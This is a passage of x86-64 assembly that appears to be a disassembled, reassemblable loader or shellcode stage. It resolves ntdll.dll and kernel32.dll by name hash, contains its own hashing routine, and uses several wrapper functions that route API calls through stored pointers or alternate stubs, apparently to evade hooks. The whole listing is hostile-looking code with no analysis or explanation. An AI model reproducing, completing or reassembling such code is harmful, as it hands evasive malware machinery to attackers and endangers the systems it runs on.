    mov qword ptr [rsp + 0x38], 0
.L3866:
    call .L7d0
.L386b:
    mov rcx, rax
.L386e:
    mov qword ptr [rsp + 0x38], rax
.L3873:
    call .L3730
.L3878:
    lea r9, [rsp + 0x30]
.L387d:
    xor r8d, r8d
.L3880:
    xor edx, edx
.L3882:
    add eax, eax
.L3884:
    mov ecx, 1
.L3889:
    mov word ptr [rsp + 0x30], ax
.L388e:
    add eax, 2
.L3891:
    mov word ptr [rsp + 0x32], ax
.L3896:
    lea rax, [rbx + 0xe8]
.L389d:
    mov qword ptr [rsp + 0x20], rax
.L38a2:
    call qword ptr [rbx + 0x140]
.L38a8:
    mov r8d, 1
.L38ae:
    mov edx, 0x56c944ae   /* module-name hash 0x56c944ae -> ntdll.dll */
.L38b3:
    xor ecx, ecx
.L38b5:
    call .L7d0
.L38ba:
    mov rdx, qword ptr [rbx + 0xd8]
.L38c1:
    mov rcx, rbx
.L38c4:
    mov r8, rax
.L38c7:
    call .Le70
.L38cc:
    movzx r9d, word ptr [rbx + 0x180]
.L38d4:
    test r9w, r9w
.L38d8:
    jne short .L3950
.L38da:
    xor r8d, r8d
.L38dd:
    xor edx, edx
.L38df:
    mov rcx, 0xffffffffffffffff
.L38e6:
    call qword ptr [rbx + 0x158]
.L38ec:
    mov r8d, 1
.L38f2:
    mov edx, 0xfe6e3d5a   /* module-name hash 0xfe6e3d5a -> kernel32.dll */
.L38f7:
    xor ecx, ecx
.L38f9:
    call .L7d0
.L38fe:
    mov rdx, qword ptr [rbx + 0xe0]
.L3905:
    mov rcx, rbx
.L3908:
    mov r8, rax
.L390b:
    call .Le70
.L3910:
    mov rdx, qword ptr [rbx + 0xe8]
.L3917:
    mov r8, qword ptr [rsp + 0x38]
.L391c:
    mov rcx, rbx
.L391f:
    call .Le70
.L3924:
    movzx r9d, word ptr [rbx + 0x180]
.L392c:
    test r9w, r9w
.L3930:
    jne short .L3978
.L3932:
    xor r8d, r8d
.L3935:
    xor edx, edx
.L3937:
    mov rcx, 0xffffffffffffffff
.L393e:
    call qword ptr [rbx + 0x158]
.L3944:
    mov rbx, qword ptr [rbp - 8]
.L3948:
    leave
.L3949:
    ret
.L394a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3950:
    mov rax, qword ptr [rbx + 0x1a8]
.L3957:
    xor r8d, r8d
.L395a:
    xor edx, edx
.L395c:
    mov rcx, 0xffffffffffffffff
.L3963:
    mov qword ptr [rsp + 0x20], rax
.L3968:
    call .Lb
.L396d:
    jmp .L38ec
.L3972:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3978:
    mov rax, qword ptr [rbx + 0x1a8]
.L397f:
    xor r8d, r8d
.L3982:
    xor edx, edx
.L3984:
    mov rcx, 0xffffffffffffffff
.L398b:
    mov qword ptr [rsp + 0x20], rax
.L3990:
    call .Lb
.L3995:
    mov rbx, qword ptr [rbp - 8]
.L3999:
    leave
.L399a:
    ret
.L399b:
    nop
.L399c:
    nop
.L399d:
    nop
.L399e:
    nop
.L399f:
    nop
.L39a0:
    mov r8d, ecx
.L39a3:
    movsx ecx, dl
.L39a6:
    add ecx, r8d
.L39a9:
    mov eax, ecx
.L39ab:
    shr eax, 8
.L39ae:
    add eax, ecx
.L39b0:
    mov ecx, eax
.L39b2:
    shl ecx, 7
.L39b5:
    xor eax, ecx
.L39b7:
    ret
.L39b8:
    nop
.L39b9:
    nop
.L39ba:
    nop
.L39bb:
    nop
.L39bc:
    nop
.L39bd:
    nop
.L39be:
    nop
.L39bf:
    nop
.L39c0:
    mov r8d, ecx
.L39c3:
    movzx ecx, dl
.L39c6:
    add ecx, r8d
.L39c9:
    mov eax, ecx
.L39cb:
    shr eax, 8
.L39ce:
    add eax, ecx
.L39d0:
    mov ecx, eax
.L39d2:
    shl ecx, 7
.L39d5:
    xor eax, ecx
.L39d7:
    ret
.L39d8:
    nop
.L39d9:
    nop
.L39da:
    nop
.L39db:
    nop
.L39dc:
    nop
.L39dd:
    nop
.L39de:
    nop
.L39df:
    nop
.L39e0:
    push rbp
.L39e1:
    mov rbp, rsp
.L39e4:
    push r13
.L39e6:
    mov r13, r8
.L39e9:
    push r12
.L39eb:
    mov r12, rdx
.L39ee:
    push rdi
.L39ef:
    push rsi
.L39f0:
    mov rsi, r9
.L39f3:
    push rbx
.L39f4:
    mov rbx, rcx
.L39f7:
    and rsp, 0xfffffffffffffff0
.L39fb:
    sub rsp, 0xb0
.L3a02:
    mov rax, qword ptr [rcx + 0x128]
.L3a09:
    mov rdi, qword ptr [rbp + 0x30]
.L3a0d:
    mov qword ptr [rsp + 0x60], rdx
.L3a12:
    lea rdx, [rsp + 0x50]
.L3a17:
    mov qword ptr [rsp + 0x50], rax
.L3a1c:
    mov eax, dword ptr [rbp + 0x38]
.L3a1f:
    mov qword ptr [rsp + 0x68], r8
.L3a24:
    lea r8, [rsp + 0x4c]
.L3a29:
    mov qword ptr [rsp + 0x80], rax
.L3a31:
    mov eax, dword ptr [rbp + 0x40]
.L3a34:
    mov dword ptr [rsp + 0x4c], 0
.L3a3c:
    mov qword ptr [rsp + 0x58], 6
.L3a45:
    mov qword ptr [rsp + 0x70], r9
.L3a4a:
    mov qword ptr [rsp + 0x78], rdi
.L3a4f:
    mov qword ptr [rsp + 0x88], rax
.L3a57:
    call .L13c0
.L3a5c:
    mov edx, dword ptr [rsp + 0x4c]
.L3a60:
    test edx, edx
.L3a62:
    jne short .L3a90
.L3a64:
    movzx eax, word ptr [rbx + 0x178]
.L3a6b:
    test ax, ax
.L3a6e:
    jne short .L3aa0
.L3a70:
    mov eax, dword ptr [rbp + 0x40]
.L3a73:
    mov r9, rdi
.L3a76:
    mov r8, rsi
.L3a79:
    mov rdx, r13
.L3a7c:
    mov rcx, r12
.L3a7f:
    mov dword ptr [rsp + 0x28], eax
.L3a83:
    mov eax, dword ptr [rbp + 0x38]
.L3a86:
    mov dword ptr [rsp + 0x20], eax
.L3a8a:
    call qword ptr [rbx + 0x128]
.L3a90:
    lea rsp, [rbp - 0x28]
.L3a94:
    pop rbx
.L3a95:
    pop rsi
.L3a96:
    pop rdi
.L3a97:
    pop r12
.L3a99:
    pop r13
.L3a9b:
    pop rbp
.L3a9c:
    ret
.L3a9d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L3aa0:
    mov dword ptr [rsp + 0x30], eax
.L3aa4:
    mov eax, dword ptr [rbp + 0x40]
.L3aa7:
    mov r9, rdi
.L3aaa:
    mov r8, rsi
.L3aad:
    mov rdx, qword ptr [rbx + 0x188]
.L3ab4:
    mov rcx, r12
.L3ab7:
    mov dword ptr [rsp + 0x28], eax
.L3abb:
    mov eax, dword ptr [rbp + 0x38]
.L3abe:
    mov qword ptr [rsp + 0x38], rdx
.L3ac3:
    mov rdx, r13
.L3ac6:
    mov dword ptr [rsp + 0x20], eax
.L3aca:
    call .L9
.L3acf:
    lea rsp, [rbp - 0x28]
.L3ad3:
    pop rbx
.L3ad4:
    pop rsi
.L3ad5:
    pop rdi
.L3ad6:
    pop r12
.L3ad8:
    pop r13
.L3ada:
    pop rbp
.L3adb:
    ret
.L3adc:
    nop
.L3add:
    nop
.L3ade:
    nop
.L3adf:
    nop
.L3ae0:
    push rbp
.L3ae1:
    mov rbp, rsp
.L3ae4:
    push r13
.L3ae6:
    mov r13d, r8d
.L3ae9:
    push r12
.L3aeb:
    mov r12, rdx
.L3aee:
    push rdi
.L3aef:
    push rsi
.L3af0:
    mov rsi, r9
.L3af3:
    push rbx
.L3af4:
    mov rbx, rcx
.L3af7:
    and rsp, 0xfffffffffffffff0
.L3afb:
    sub rsp, 0xb0
.L3b02:
    mov rax, qword ptr [rcx + 0x148]
.L3b09:
    mov rdi, qword ptr [rbp + 0x30]
.L3b0d:
    mov qword ptr [rsp + 0x60], rdx
.L3b12:
    lea rdx, [rsp + 0x50]
.L3b17:
    mov qword ptr [rsp + 0x50], rax
.L3b1c:
    mov eax, r8d
.L3b1f:
    lea r8, [rsp + 0x4c]
.L3b24:
    mov qword ptr [rsp + 0x68], rax
.L3b29:
    mov eax, dword ptr [rbp + 0x38]
.L3b2c:
    mov dword ptr [rsp + 0x4c], 0
.L3b34:
    mov qword ptr [rsp + 0x80], rax
.L3b3c:
    mov eax, dword ptr [rbp + 0x40]
.L3b3f:
    mov qword ptr [rsp + 0x58], 6
.L3b48:
    mov qword ptr [rsp + 0x70], r9
.L3b4d:
    mov qword ptr [rsp + 0x78], rdi
.L3b52:
    mov qword ptr [rsp + 0x88], rax
.L3b5a:
    call .L13c0
.L3b5f:
    mov edx, dword ptr [rsp + 0x4c]
.L3b63:
    test edx, edx
.L3b65:
    jne short .L3b93
.L3b67:
    movzx eax, word ptr [rbx + 0x17c]
.L3b6e:
    test ax, ax
.L3b71:
    jne short .L3ba0
.L3b73:
    mov eax, dword ptr [rbp + 0x40]
.L3b76:
    mov r9, rdi
.L3b79:
    mov r8, rsi
.L3b7c:
    mov edx, r13d
.L3b7f:
    mov rcx, r12
.L3b82:
    mov dword ptr [rsp + 0x28], eax
.L3b86:
    mov eax, dword ptr [rbp + 0x38]
.L3b89:
    mov dword ptr [rsp + 0x20], eax
.L3b8d:
    call qword ptr [rbx + 0x148]
.L3b93:
    lea rsp, [rbp - 0x28]
.L3b97:
    pop rbx
.L3b98:
    pop rsi
.L3b99:
    pop rdi
.L3b9a:
    pop r12
.L3b9c:
    pop r13
.L3b9e:
    pop rbp
.L3b9f:
    ret
.L3ba0:
    mov dword ptr [rsp + 0x30], eax
.L3ba4:
    mov eax, dword ptr [rbp + 0x40]
.L3ba7:
    mov r9, rdi
.L3baa:
    mov r8, rsi
.L3bad:
    mov rdx, qword ptr [rbx + 0x198]
.L3bb4:
    mov rcx, r12
.L3bb7:
    mov dword ptr [rsp + 0x28], eax
.L3bbb:
    mov eax, dword ptr [rbp + 0x38]
.L3bbe:
    mov qword ptr [rsp + 0x38], rdx
.L3bc3:
    mov edx, r13d
.L3bc6:
    mov dword ptr [rsp + 0x20], eax
.L3bca:
    call .L11
.L3bcf:
    lea rsp, [rbp - 0x28]
.L3bd3:
    pop rbx
.L3bd4:
    pop rsi
.L3bd5:
    pop rdi
.L3bd6:
    pop r12
.L3bd8:
    pop r13
.L3bda:
    pop rbp
.L3bdb:
    ret
.L3bdc:
    nop
.L3bdd:
    nop
.L3bde:
    nop
.L3bdf:
    nop
.L3be0:
    push rbp
.L3be1:
    mov rbp, rsp
.L3be4:
    push r13
.L3be6:
    mov r13, r8
.L3be9:
    push r12
.L3beb:
    mov r12, rdx
.L3bee:
    push rdi
.L3bef:
    push rsi
.L3bf0:
    mov rsi, r9
.L3bf3:
    push rbx
.L3bf4:
    mov rbx, rcx
.L3bf7:
    and rsp, 0xfffffffffffffff0
.L3bfb:
    sub rsp, 0xb0
.L3c02:
    mov rax, qword ptr [rcx + 0x130]
.L3c09:
    mov rdi, qword ptr [rbp + 0x38]
.L3c0d:
    mov qword ptr [rsp + 0x60], rdx
.L3c12:
    lea rdx, [rsp + 0x50]
.L3c17:
    mov qword ptr [rsp + 0x50], rax
.L3c1c:
    mov eax, dword ptr [rbp + 0x30]
.L3c1f:
    mov qword ptr [rsp + 0x68], r8
.L3c24:
    lea r8, [rsp + 0x4c]
.L3c29:
    mov dword ptr [rsp + 0x4c], 0
.L3c31:
    mov qword ptr [rsp + 0x58], 5
.L3c3a:
    mov qword ptr [rsp + 0x70], r9
.L3c3f:
    mov qword ptr [rsp + 0x78], rax
.L3c44:
    mov qword ptr [rsp + 0x80], rdi
.L3c4c:
    call .L13c0
.L3c51:
    mov edx, dword ptr [rsp + 0x4c]
.L3c55:
    test edx, edx
.L3c57:
    jne short .L3c7d
.L3c59:
    movzx eax, word ptr [rbx + 0x17a]
.L3c60:
    test ax, ax
.L3c63:
    jne short .L3c90
.L3c65:
    mov qword ptr [rsp + 0x20], rdi
.L3c6a:
    mov r9d, dword ptr [rbp + 0x30]
.L3c6e:
    mov r8, rsi
.L3c71:
    mov rdx, r13
.L3c74:
    mov rcx, r12
.L3c77:
    call qword ptr [rbx + 0x130]
.L3c7d:
    lea rsp, [rbp - 0x28]
.L3c81:
    pop rbx
.L3c82:
    pop rsi
.L3c83:
    pop rdi
.L3c84:
    pop r12
.L3c86:
    pop r13
.L3c88:
    pop rbp
.L3c89:
    ret
.L3c8a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3c90:
    mov qword ptr [rsp + 0x20], rdi
.L3c95:
    mov r9d, dword ptr [rbp + 0x30]
.L3c99:
    mov r8, rsi
.L3c9c:
    mov rcx, r12
.L3c9f:
    mov rdx, qword ptr [rbx + 0x190]
.L3ca6:
    mov dword ptr [rsp + 0x28], eax
.L3caa:
    mov qword ptr [rsp + 0x30], rdx
.L3caf:
    mov rdx, r13
.L3cb2:
    call .Ld
.L3cb7:
    lea rsp, [rbp - 0x28]
.L3cbb:
    pop rbx
.L3cbc:
    pop rsi
.L3cbd:
    pop rdi
.L3cbe:
    pop r12
.L3cc0:
    pop r13
.L3cc2:
    pop rbp
.L3cc3:
    ret
.L3cc4:
    nop
.L3cc5:
    nop
.L3cc6:
    nop
.L3cc7:
    nop
.L3cc8:
    nop
.L3cc9:
    nop
.L3cca:
    nop
.L3ccb:
    nop
.L3ccc:
    nop
.L3ccd:
    nop
.L3cce:
    nop
.L3ccf:
    nop
.L3cd0:
    sub rsp, 0x48
.L3cd4:
    movzx eax, word ptr [rcx + 0x1b8]
.L3cdb:
    mov r10, rdx
.L3cde:
    mov edx, r8d
.L3ce1:
    mov r11, qword ptr [rsp + 0x78]
.L3ce6:
    mov r8, r9
.L3ce9:
    mov r9d, dword ptr [rsp + 0x70]
.L3cee:
    test ax, ax
.L3cf1:
    jne short .L3d10
.L3cf3:
    mov qword ptr [rsp + 0x70], r11
.L3cf8:
    mov rax, qword ptr [rcx + 0x1b0]
.L3cff:
    mov rcx, r10
.L3d02:
    add rsp, 0x48
.L3d06:
    jmp rax
.L3d08:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3d10:
    mov rcx, qword ptr [rcx + 0x1c0]
.L3d17:
    mov dword ptr [rsp + 0x28], eax
.L3d1b:
    mov qword ptr [rsp + 0x20], r11
.L3d20:
    mov qword ptr [rsp + 0x30], rcx
.L3d25:
    mov rcx, r10
.L3d28:
    call .Lf
.L3d2d:
    add rsp, 0x48
.L3d31:
    ret
.L3d32:
    nop
.L3d33:
    nop
.L3d34:
    nop
.L3d35:
    nop
.L3d36:
    nop
.L3d37:
    nop
.L3d38:
    nop
.L3d39:
    nop
.L3d3a:
    nop
.L3d3b:
    nop
.L3d3c:
    nop
.L3d3d:
    nop
.L3d3e:
    nop
.L3d3f:
    nop
.L3d40:
    push rbp
.L3d41:
    mov rbp, rsp
.L3d44:
    push r15
.L3d46:
    push r14
.L3d48:
    push r13
.L3d4a:
    mov r13, r8
.L3d4d:
    push r12
.L3d4f:
    mov r12, rdx
.L3d52:
    push rdi
.L3d53:
    mov rdi, r9
.L3d56:
    push rsi
.L3d57:
    push rbx
.L3d58:
    mov rbx, rcx
.L3d5b:
    and rsp, 0xfffffffffffffff0
.L3d5f:
    sub rsp, 0xd0
.L3d66:
    mov rsi, qword ptr [rbp + 0x30]
.L3d6a:
    mov r14, qword ptr [rbp + 0x50]
.L3d6e:
    mov rax, qword ptr [rcx + 0x150]
.L3d75:
    mov r15, qword ptr [rbp + 0x58]
.L3d79:
    mov qword ptr [rsp + 0x80], rdx
.L3d81:
    lea rdx, [rsp + 0x70]
.L3d86:
    mov qword ptr [rsp + 0x88], r8
.L3d8e:
    lea r8, [rsp + 0x6c]
.L3d93:
    mov qword ptr [rsp + 0x70], rax
.L3d98:
    mov rax, qword ptr [rbp + 0x38]
.L3d9c:
    mov dword ptr [rsp + 0x6c], 0
.L3da4:
    mov qword ptr [rsp + 0xa0], rax
.L3dac:
    mov rax, qword ptr [rbp + 0x40]
.L3db0:
    mov qword ptr [rsp + 0x78], 9
.L3db9:
    mov qword ptr [rsp + 0xa8], rax
.L3dc1:
    mov eax, dword ptr [rbp + 0x48]
.L3dc4:
    mov qword ptr [rsp + 0x90], r9
.L3dcc:
    mov qword ptr [rsp + 0x98], rsi
.L3dd4:
    mov qword ptr [rsp + 0xb0], rax
.L3ddc:
    mov qword ptr [rsp + 0xb8], r14
.L3de4:
    mov qword ptr [rsp + 0xc0], r15
.L3dec:
    call .L13c0
.L3df1:
    mov edx, dword ptr [rsp + 0x6c]
.L3df5:
    test edx, edx
.L3df7:
    jne short .L3e3a
.L3df9:
    movzx eax, word ptr [rbx + 0x17e]
.L3e00:
    test ax, ax
.L3e03:
    jne short .L3e50
.L3e05:
    mov eax, dword ptr [rbp + 0x48]
.L3e08:
    mov qword ptr [rsp + 0x40], r15
.L3e0d:
    mov r9, rsi
.L3e10:
    mov r8, rdi
.L3e13:
    mov qword ptr [rsp + 0x38], r14
.L3e18:
    mov rdx, r13
.L3e1b:
    mov rcx, r12
.L3e1e:
    mov dword ptr [rsp + 0x30], eax
.L3e22:
    mov rax, qword ptr [rbp + 0x40]
.L3e26:
    mov qword ptr [rsp + 0x28], rax
.L3e2b:
    mov rax, qword ptr [rbp + 0x38]
.L3e2f:
    mov qword ptr [rsp + 0x20], rax
.L3e34:
    call qword ptr [rbx + 0x150]
.L3e3a:
    lea rsp, [rbp - 0x38]
.L3e3e:
    pop rbx
.L3e3f:
    pop rsi
.L3e40:
    pop rdi
.L3e41:
    pop r12
.L3e43:
    pop r13
.L3e45:
    pop r14
.L3e47:
    pop r15
.L3e49:
    pop rbp
.L3e4a:
    ret
.L3e4b:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3e50:
    mov dword ptr [rsp + 0x48], eax
.L3e54:
    mov eax, dword ptr [rbp + 0x48]
.L3e57:
    mov r9, rsi
.L3e5a:
    mov r8, rdi
.L3e5d:
    mov rdx, qword ptr [rbx + 0x1a0]
.L3e64:
    mov qword ptr [rsp + 0x40], r15
.L3e69:
    mov rcx, r12
.L3e6c:
    mov dword ptr [rsp + 0x30], eax
.L3e70:
    mov rax, qword ptr [rbp + 0x40]
.L3e74:
    mov qword ptr [rsp + 0x50], rdx
.L3e79:
    mov rdx, r13
.L3e7c:
    mov qword ptr [rsp + 0x28], rax
.L3e81:
    mov rax, qword ptr [rbp + 0x38]
.L3e85:
    mov qword ptr [rsp + 0x38], r14
.L3e8a:
    mov qword ptr [rsp + 0x20], rax
.L3e8f:
    call .L13
.L3e94:
    jmp short .L3e3a
.L3e96:
    nop
.L3e97:
    nop
.L3e98:
    nop
.L3e99:
    nop
.L3e9a:
    nop
.L3e9b:
    nop
.L3e9c:
    nop
.L3e9d:
    nop
.L3e9e:
    nop
.L3e9f:
    nop

/* trailing constant table: 32 bytes (all -1 / 0 pairs), kept in place for layout parity */
.Lstage_tail_data:
    .byte 0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00
    .byte 0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00
